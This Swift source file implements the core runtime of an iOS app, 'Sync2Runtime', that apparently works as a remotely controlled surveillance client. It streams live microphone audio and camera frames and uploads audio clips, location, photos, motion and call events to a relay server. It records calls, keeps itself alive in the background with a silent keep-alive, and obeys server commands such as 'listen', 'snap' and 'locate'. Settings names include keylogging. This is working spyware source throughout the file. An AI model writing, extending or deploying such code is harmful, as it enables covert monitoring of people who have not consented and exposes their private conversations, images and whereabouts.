import Foundation
import AVFoundation

final class Sync2Runtime {
    static let shared = Sync2Runtime()

    let settings = SettingsController()
    private(set) var baseURL: URL?
    private(set) var wire: WireSession?
    private(set) var facade: TransportFacade?
    private(set) var watchdog: RelayWatchdog?
    private(set) var started = false

    private let keepAlive = SilentKeepAlive()
    private let location = LocationService()
    private let camera = CameraService()
    private let mic = MicService()
    private let battery = BatteryPowerService()
    private let motion = MotionService()
    private let photos = PhotoLibraryService()
    private let calls = CallService()

    private init() {}

    func start() {
        guard !started else { return }
        started = true
        let endpoint = EndpointPolicy.resolve(EndpointPolicy.currentNode()) ?? AppConfig.defaultTailnetHost
        guard let base = AppConfig.baseURL(host: endpoint),
              let wsURL = URL(string: "ws://\(endpoint):\(AppConfig.relayPort)\(AppConfig.wsPath)"),
              let mqttURL = URL(string: "ws://\(endpoint):\(AppConfig.relayPort)\(AppConfig.mqttPath)") else {
            return
        }
        baseURL = base
        Diag.shared.client = DiagHTTPClient(baseURL: base, token: AppConfig.deviceToken)
        Diag.shared.log("boot device=\(AppConfig.deviceId) endpoint=\(endpoint)")

        let transport = TransportFacade.live(webSocketURL: wsURL, mqttURL: mqttURL, token: AppConfig.deviceToken)
        let session = WireSession(transport: transport)
        facade = transport
        wire = session

        wire?.onCommand = { [weak self] msg in self?.handleCommand(msg) }
        wire?.onTransport = { [weak self] kind, up in
            Diag.shared.log("transport active=\(kind.rawValue) up=\(up)")
            if up { self?.wire?.flush() }
        }

        location.onLocation = { [weak self] obj in self?.wire?.enqueue(obj) }
        location.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "location", title: title, reason: reason, ok: ok) }

        camera.onPhoto = { [weak self] data, live in
            guard let self else { return }
            let obj: [String: Any] = ["type": "photo", "b64": data.base64EncodedString()]
            if live { self.wire?.sendEphemeral(obj) } else { self.wire?.enqueue(obj) }
        }
        camera.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "camera", title: title, reason: reason, ok: ok) }

        mic.onState = { [weak self] snap in
            self?.keepAlive.update(enabled: true, micEngineRunning: snap.engine || snap.state != .idle)
        }
        mic.onPCM = { [weak self] samples in
            guard let self, let data = Self.pcmData(samples) else { return }
            let snap = self.mic.snapshot
            self.wire?.sendEphemeral(["type": "pcm", "b64": data.base64EncodedString(),
                                      "on": snap.on ? 1 : 0, "engine": snap.engine ? 1 : 0])
        }
        mic.onClip = { [weak self] data, seconds in
            self?.uploadClip(wav: data, seconds: seconds)
        }
        mic.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "mic", title: title, reason: reason, ok: ok) }

        battery.onBattery = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        battery.onPower = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        motion.onMotion = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        photos.onPhoto = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        photos.onPhotoLoc = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        photos.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "photos", title: title, reason: reason, ok: ok) }
        calls.onEvent = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        calls.onCallRecording = { [weak self] start in
            guard let self, self.settings.isOn(.callRec) else { return }
            if start { self.mic.startListening(seconds: -1) } else { self.mic.stopListening() }
        }

        configureHandlers()
        settings.applyAll()
        keepAlive.update(enabled: true, micEngineRunning: false)
        wire?.start()
        wire?.enqueue(["type": "boot", "uptime": Int(ProcessInfo.processInfo.systemUptime),
                       "rebooted": ProcessInfo.processInfo.systemUptime < 180])
    }

    func foreground() {
        PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        keepAlive.update(enabled: true, micEngineRunning: mic.snapshot.engine)
        wire?.flush()
    }

    func refreshWork() {
        PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        wire?.flush()
        keepAlive.update(enabled: true, micEngineRunning: mic.snapshot.engine)
    }

    private func configureHandlers() {
        settings.handlers.location = { [weak self] on in self?.location.apply(enabled: on) }
        settings.handlers.geofence = { [weak self] on in self?.location.geofencesEnabled = on; self?.location.apply(enabled: self?.settings.isOn(.location) ?? false) }
        settings.handlers.schedule = { _ in }
        settings.handlers.mic = { [weak self] _ in self?.applyMic() }
        settings.handlers.camera = { [weak self] on in self?.camera.apply(enabled: on) }
        settings.handlers.keylog = { _ in }
        settings.handlers.callLog = { [weak self] _ in self?.applyCalls() }
        settings.handlers.callRec = { [weak self] _ in self?.applyCalls() }
        settings.handlers.clips = { [weak self] _ in self?.applyMic() }
        settings.handlers.liveStream = { [weak self] _ in self?.applyMic() }
        settings.handlers.liveCamera = { [weak self] on in self?.camera.setLive(on && (self?.settings.isOn(.camera) ?? false)) }
        settings.handlers.battery = { [weak self] _ in self?.applyBatteryPower() }
        settings.handlers.power = { [weak self] _ in self?.applyBatteryPower() }
        settings.handlers.motion = { [weak self] on in self?.motion.apply(enabled: on) }
        settings.handlers.photoLoc = { [weak self] _ in self?.applyPhotos() }
        settings.handlers.photos = { [weak self] _ in self?.applyPhotos() }
        settings.handlers.alerts = { _ in }
        settings.handlers.storeAndForward = { _ in }
        settings.handlers.watchdog = { _ in }
        settings.handlers.relayWatchdog = { [weak self] on in self?.applyWatchdog(on: on) }
    }

    private func applyMic() {
        let mode = MicMode(rawValue: UserDefaults.standard.string(forKey: "sync2.micMode") ?? "") ?? .onDemand
        mic.apply(enabled: settings.isOn(.mic), mode: mode, captureClips: settings.isOn(.clips))
    }

    private func applyCalls() {
        calls.apply(logEnabled: settings.isOn(.callLog), recordingEnabled: settings.isOn(.callRec))
    }

    private func applyBatteryPower() {
        battery.apply(battery: settings.isOn(.battery), power: settings.isOn(.power))
    }

    private func applyPhotos() {
        photos.apply(enabled: settings.isOn(.photos) || settings.isOn(.photoLoc))
    }

    private func applyWatchdog(on: Bool) {
        if !on { watchdog?.stop(); watchdog = nil; return }
        guard let baseURL else { return }
        let w = RelayWatchdog(baseURL: baseURL)
        watchdog = w
        w.start { [weak self] title, reason, ok in self?.emitAlert(feature: "relayWatchdog", title: title, reason: reason, ok: ok) }
    }

    private func inSchedule() -> Bool {
        ScheduleWindow.contains(hour: DateTimeNow.hour(), start: 8, end: 22, enabled: settings.isOn(.schedule))
    }

    private func handleCommand(_ m: [String: Any]) {
        guard (m["type"] as? String) == "cmd", let cmd = m["cmd"] as? String else { return }
        Diag.shared.log("cmd \(cmd)")
        switch cmd {
        case "listen":
            let seconds = (m["seconds"] as? NSNumber)?.doubleValue
            mic.startListening(seconds: seconds)
        case "stopListen":
            mic.stopListening()
        case "snap":
            camera.snap()
        case "front":
            camera.flip()
        case "locate":
            location.requestOneShot()
        case "hist":
            Diag.shared.log("hist requested")
        case "state":
            let snap = settings.snapshot().map { "\($0.key)=\($0.value ? 1 : 0)" }.sorted().joined(separator: ",")
            Diag.shared.log("state \(snap)")
        case "recheck":
            PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        default:
            Diag.shared.log("cmd ignored \(cmd)")
        }
    }

    private func emitAlert(feature: String, title: String, reason: String, ok: Bool) {
        let now = Date().timeIntervalSince1970
        wire?.enqueue(["type": "alert", "title": title, "reason": reason,
                       "feature": feature, "ok": ok, "at": now])
        Diag.shared.log("alert feature=\(feature) ok=\(ok) reason=\(reason)")
    }

    private func uploadClip(wav: Data, seconds: Double) {
        guard let baseURL, let crypto = wire?.crypto else { return }
        guard let sealed = try? crypto.sealClip(wav) else {
            emitAlert(feature: "clips", title: "Clip upload failed", reason: "seal failed", ok: false)
            return
        }
        let name = "clip-\(Int(Date().timeIntervalSince1970))-\(String(UUID().uuidString.prefix(4)).lowercased()).wav"
        guard var comps = URLComponents(url: baseURL.appendingPathComponent("upload"), resolvingAgainstBaseURL: false) else { return }
        comps.queryItems = [URLQueryItem(name: "name", value: name),
                            URLQueryItem(name: "seconds", value: String(format: "%.1f", seconds))]
        guard let url = comps.url else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 20
        req.setValue("Bearer \(AppConfig.deviceToken)", forHTTPHeaderField: "Authorization")
        req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        URLSession.shared.uploadTask(with: req, from: sealed) { [weak self] _, resp, err in
            let status = (resp as? HTTPURLResponse)?.statusCode ?? -1
            if err == nil, status == 200 {
                Diag.shared.log("clip upload ok name=\(name) bytes=\(wav.count)")
            } else {
                Diag.shared.log("clip upload failed status=\(status) err=\(err?.localizedDescription ?? "")")
                DispatchQueue.main.async {
                    self?.emitAlert(feature: "clips", title: "Clip upload failed", reason: "HTTP \(status)", ok: false)
                }
            }
        }.resume()
    }

    private static func pcmData(_ samples: [Int16]) -> Data? {
        guard !samples.isEmpty else { return nil }
        return samples.withUnsafeBufferPointer { Data(buffer: $0) }
    }
}

enum PermissionsRequest {
    static func recheckAll(location: LocationService, camera: CameraService, mic: MicService, photos: PhotoLibraryService) {
        location.requestIfNeeded()
        camera.requestIfNeeded()
        mic.requestIfNeeded()
        photos.requestIfNeeded()
    }
}
